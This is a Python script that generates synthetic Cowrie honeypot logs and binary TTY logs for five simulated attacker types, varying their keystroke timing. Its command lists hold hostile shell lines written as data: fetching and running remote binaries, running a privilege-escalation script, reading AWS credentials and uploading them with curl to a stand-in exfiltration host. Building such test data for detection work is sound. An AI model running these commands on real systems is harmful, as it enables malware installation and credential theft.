#!/usr/bin/env python3
"""
High-Fidelity Cowrie Honeypot Log & TTY Log Generator
Generates realistic cowrie.json and binary ttylog files representing 5 distinct attacker archetypes:
  1. Automated Miner / Botnet Dropper (near-zero typing latency, instant batch commands)
  2. Human Reconnaissance Hacker (natural keystroke flight times, honeypot evasion checks)
  3. Paste-Heavy Script Kiddie (mix of slow typing and instantaneous payload pasting)
  4. Bot-to-Human Handover (initial machine-speed commands, then pause, then human typing)
  5. Canary File Triggered Attacker (credential harvester opening canary tokens)
"""

import json
import os
import random
import struct
import time
from datetime import datetime, timezone, timedelta
from pathlib import Path

def write_ttylog(filepath: Path, packets: list):
    """
    Writes binary Cowrie ttylog format:
    Each packet: (sec_offset, usec_offset, data_bytes)
    Header: struct.pack('<III', len(data), sec, usec)
    """
    filepath.parent.mkdir(parents=True, exist_ok=True)
    with open(filepath, "wb") as f:
        for sec, usec, data in packets:
            data_bytes = data.encode("utf-8", errors="ignore") if isinstance(data, str) else data
            header = struct.pack("<III", len(data_bytes), int(sec), int(usec))
            f.write(header + data_bytes)

def generate_dataset(output_dir: str = "data/raw", num_sessions: int = 75):
    raw_dir = Path(output_dir)
    raw_dir.mkdir(parents=True, exist_ok=True)
    tty_dir = raw_dir / "tty"
    tty_dir.mkdir(parents=True, exist_ok=True)
    
    cowrie_json_path = raw_dir / "cowrie.json"
    
    # Archetype profiles
    # 0: Botnet Dropper, 1: Human Recon, 2: Script Kiddie, 3: Bot-to-Human Handover, 4: Canary Harvester
    archetype_weights = [0.35, 0.25, 0.20, 0.10, 0.10]
    
    start_base = datetime(2026, 9, 1, 10, 0, 0, tzinfo=timezone.utc)
    all_events = []
    
    attacker_ips = {
        "bot_c2_1": "194.26.29.112",
        "bot_c2_2": "45.154.255.89",
        "human_actor_1": "185.220.101.5",
        "human_actor_2": "198.51.100.42",
        "script_kiddie_1": "91.240.118.17",
        "apt_handover_1": "103.251.167.20"
    }

    print(f"[*] Generating {num_sessions} realistic honeypot sessions...")
    
    for s_idx in range(num_sessions):
        rand_hex = f"{random.randint(1000, 9999):x}"
        session_id = f"sess_{s_idx+1:04d}_{rand_hex}"
        archetype = random.choices([0, 1, 2, 3, 4], weights=archetype_weights)[0]
        
        session_time = start_base + timedelta(hours=s_idx * 4, minutes=random.randint(5, 55))
        current_ts = session_time.timestamp()
        
        # Select IP
        if archetype == 0:
            src_ip = random.choice([attacker_ips["bot_c2_1"], attacker_ips["bot_c2_2"], f"185.196.{random.randint(1,254)}.{random.randint(1,254)}"])
            username, password = random.choice([("root", "123456"), ("root", "admin"), ("admin", "admin123"), ("user", "12345")])
        elif archetype == 1:
            src_ip = attacker_ips["human_actor_1"] if random.random() < 0.6 else attacker_ips["human_actor_2"]
            username, password = random.choice([("root", "toor"), ("ubuntu", "ubuntu"), ("admin", "password123")])
        elif archetype == 2:
            src_ip = attacker_ips["script_kiddie_1"]
            username, password = ("root", "123456")
        elif archetype == 3:
            src_ip = attacker_ips["apt_handover_1"]
            username, password = ("support", "support123")
        else: # 4: Canary
            src_ip = "192.0.2." + str(random.randint(10, 80))
            username, password = ("root", "root")

        # Session Open event
        all_events.append({
            "eventid": "cowrie.session.connect",
            "session": session_id,
            "src_ip": src_ip,
            "src_port": random.randint(30000, 65000),
            "dst_ip": "10.0.0.50",
            "dst_port": 22,
            "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
        })
        
        # Login event
        current_ts += random.uniform(1.2, 3.5)
        all_events.append({
            "eventid": "cowrie.login.success",
            "session": session_id,
            "src_ip": src_ip,
            "username": username,
            "password": password,
            "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
        })

        tty_packets = []
        commands = []
        tty_rel_sec = 0.0
        
        # Commands generation based on archetype
        if archetype == 0: # Automated Botnet / Dropper
            cmd_list = [
                "uname -a",
                "cat /proc/cpuinfo | grep 'model name' | head -n 1",
                "cd /tmp || cd /var/run || cd /mnt || cd /root; wget http://194.26.29.112/bins/arm7; curl -O http://194.26.29.112/bins/x86",
                "chmod 777 arm7 x86",
                "./x86 bot.init",
                "rm -f arm7 x86",
                "history -c"
            ]
            for cmd in cmd_list:
                current_ts += random.uniform(0.1, 0.4) # Automated rapid burst
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                commands.append(cmd)
                if "wget" in cmd or "curl" in cmd:
                    all_events.append({
                        "eventid": "cowrie.session.file_download",
                        "session": session_id,
                        "src_ip": src_ip,
                        "url": "http://194.26.29.112/bins/x86",
                        "shasum": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                        "timestamp": datetime.fromtimestamp(current_ts + 0.1, tz=timezone.utc).isoformat()
                    })
                # In TTY log, bots send entire command at once (1 chunk, zero flight time)
                tty_rel_sec += random.uniform(0.1, 0.3)
                sec_part = int(tty_rel_sec)
                usec_part = int((tty_rel_sec - sec_part) * 1_000_000)
                tty_packets.append((sec_part, usec_part, cmd + "\n"))

        elif archetype == 1: # Human Reconnaissance Hacker
            cmd_list = [
                "whoami",
                "id",
                "uname -a",
                "cat /proc/cpuinfo",
                "uptime",
                "lscpu",
                "cat /proc/mounts",
                "free -m",
                "ps aux",
                "ls -la /home",
                "cat /etc/issue"
            ]
            # Human has think time to first command
            current_ts += random.uniform(4.0, 10.0)
            tty_rel_sec += random.uniform(4.0, 10.0)
            
            for cmd in cmd_list:
                commands.append(cmd)
                # Type characters one by one with human-like flight times (120ms - 400ms)
                # Introduce occasional typo and backspace (\x7f)
                chars = list(cmd)
                if random.random() < 0.35: # typo injection
                    err_pos = random.randint(1, max(1, len(chars)-2))
                    chars.insert(err_pos, random.choice(["x", "q", "1", "s"]))
                    chars.insert(err_pos + 1, "\x7f") # backspace
                
                cmd_start_ts = current_ts
                for ch in chars:
                    flight = random.gauss(0.24, 0.08)
                    if flight < 0.05: flight = 0.05
                    tty_rel_sec += flight
                    current_ts += flight
                    sec_part = int(tty_rel_sec)
                    usec_part = int((tty_rel_sec - sec_part) * 1_000_000)
                    tty_packets.append((sec_part, usec_part, ch))
                
                # Enter key
                tty_rel_sec += 0.3
                current_ts += 0.3
                sec_part = int(tty_rel_sec)
                usec_part = int((tty_rel_sec - sec_part) * 1_000_000)
                tty_packets.append((sec_part, usec_part, "\n"))
                
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                # Think time before next command
                pause = random.uniform(2.5, 8.0)
                current_ts += pause
                tty_rel_sec += pause

        elif archetype == 2: # Paste-Heavy Script Kiddie
            # Types 1 or 2 small commands slowly, then pastes giant payload
            cmd_list = [
                "uname -a",
                "wget http://scriptkiddie.org/linpeas.sh -O /tmp/lp.sh; chmod +x /tmp/lp.sh; /tmp/lp.sh > /tmp/out.txt",
                "cat /tmp/out.txt | grep -i vulnerable",
                "rm -f /tmp/lp.sh /tmp/out.txt"
            ]
            current_ts += random.uniform(2.0, 5.0)
            tty_rel_sec += 2.0
            
            for idx, cmd in enumerate(cmd_list):
                commands.append(cmd)
                if idx == 1: # The pasted long command!
                    # Pasted instantly (< 10ms for 100 characters)
                    tty_rel_sec += 0.015
                    current_ts += 0.015
                    sec_part = int(tty_rel_sec)
                    usec_part = int((tty_rel_sec - sec_part) * 1_000_000)
                    tty_packets.append((sec_part, usec_part, cmd + "\n"))
                else:
                    for ch in cmd:
                        flight = random.uniform(0.12, 0.28)
                        tty_rel_sec += flight
                        current_ts += flight
                        sec_p = int(tty_rel_sec)
                        usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                        tty_packets.append((sec_p, usec_p, ch))
                    tty_rel_sec += 0.2
                    current_ts += 0.2
                    sec_p = int(tty_rel_sec)
                    usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                    tty_packets.append((sec_p, usec_p, "\n"))
                
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                current_ts += random.uniform(1.0, 4.0)
                tty_rel_sec += 2.0

        elif archetype == 3: # Bot-to-Human Handover
            # Phase A: Automated script runs first (fast batch)
            bot_cmds = ["id", "uname -a", "cat /etc/passwd"]
            for cmd in bot_cmds:
                current_ts += 0.15
                tty_rel_sec += 0.15
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                commands.append(cmd)
                sec_p = int(tty_rel_sec)
                usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                tty_packets.append((sec_p, usec_p, cmd + "\n"))
            
            # Phase B: Operator takes over after 25 second notification pause
            current_ts += 25.0
            tty_rel_sec += 25.0
            
            human_cmds = [
                "ls -la /var/www",
                "cat /proc/cpuinfo",
                "find / -name '*.conf' 2>/dev/null | head -n 20",
                "crontab -l"
            ]
            for cmd in human_cmds:
                commands.append(cmd)
                for ch in cmd:
                    flight = random.gauss(0.26, 0.07)
                    if flight < 0.08: flight = 0.08
                    tty_rel_sec += flight
                    current_ts += flight
                    sec_p = int(tty_rel_sec)
                    usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                    tty_packets.append((sec_p, usec_p, ch))
                tty_rel_sec += 0.25
                current_ts += 0.25
                sec_p = int(tty_rel_sec)
                usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                tty_packets.append((sec_p, usec_p, "\n"))
                
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                current_ts += random.uniform(3.0, 7.0)
                tty_rel_sec += 3.0

        else: # 4: Canary Credential Harvester
            cmd_list = [
                "ls -la ~/",
                "cat ~/.aws/credentials",
                "cat passwords.txt",
                "tar -czf /tmp/creds.tar.gz ~/.aws passwords.txt",
                "curl -F file=@/tmp/creds.tar.gz http://evil-exfil.xyz/drop"
            ]
            current_ts += random.uniform(3.0, 6.0)
            tty_rel_sec += 3.0
            for cmd in cmd_list:
                commands.append(cmd)
                for ch in cmd:
                    flight = random.gauss(0.20, 0.05)
                    if flight < 0.05: flight = 0.05
                    tty_rel_sec += flight
                    current_ts += flight
                    sec_p = int(tty_rel_sec)
                    usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                    tty_packets.append((sec_p, usec_p, ch))
                tty_rel_sec += 0.3
                current_ts += 0.3
                sec_p = int(tty_rel_sec)
                usec_p = int((tty_rel_sec - sec_p) * 1_000_000)
                tty_packets.append((sec_p, usec_p, "\n"))
                
                all_events.append({
                    "eventid": "cowrie.command.input",
                    "session": session_id,
                    "src_ip": src_ip,
                    "input": cmd,
                    "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
                })
                current_ts += random.uniform(2.0, 5.0)
                tty_rel_sec += 2.0

        # Session Close event
        current_ts += random.uniform(1.0, 3.0)
        all_events.append({
            "eventid": "cowrie.session.closed",
            "session": session_id,
            "src_ip": src_ip,
            "duration": round(current_ts - session_time.timestamp(), 2),
            "timestamp": datetime.fromtimestamp(current_ts, tz=timezone.utc).isoformat()
        })
        
        # Write TTY binary log file
        write_ttylog(tty_dir / session_id, tty_packets)

    # Sort events by timestamp and write cowrie.json
    all_events.sort(key=lambda x: x["timestamp"])
    with open(cowrie_json_path, "w", encoding="utf-8") as f:
        for ev in all_events:
            f.write(json.dumps(ev) + "\n")
            
    print(f"[+] Generated {len(all_events)} JSON events in {cowrie_json_path}")
    print(f"[+] Generated binary TTY logs for {num_sessions} sessions in {tty_dir}")

if __name__ == "__main__":
    generate_dataset()
